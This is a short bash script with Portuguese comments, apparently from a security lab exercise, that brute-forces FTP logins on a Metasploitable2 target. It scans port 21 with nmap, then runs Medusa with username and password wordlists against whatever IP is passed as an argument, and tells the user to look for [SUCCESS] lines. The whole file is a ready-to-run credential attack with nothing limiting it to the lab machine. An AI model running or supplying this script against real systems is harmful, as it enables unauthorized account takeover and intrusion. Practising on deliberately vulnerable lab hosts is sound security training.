#!/bin/bash
# ftp_bruteforce.sh
# Simulação de ataque de força bruta ao serviço FTP do Metasploitable2
# Uso: ./ftp_bruteforce.sh <IP_DO_ALVO>

if [ -z "$1" ]; then
  echo "Uso: $0 <IP_DO_ALVO>"
  exit 1
fi

TARGET_IP="$1"
USERS="../wordlists/usuarios.txt"
PASSWORDS="../wordlists/senhas.txt"

echo "[*] Verificando se a porta 21 (FTP) está aberta em $TARGET_IP..."
nmap -p 21 "$TARGET_IP"

echo "[*] Iniciando ataque de força bruta via Medusa (módulo FTP)..."
medusa -h "$TARGET_IP" -U "$USERS" -P "$PASSWORDS" -M ftp -t 4

echo "[*] Ataque finalizado. Verifique a saída acima por linhas marcadas como [SUCCESS]."
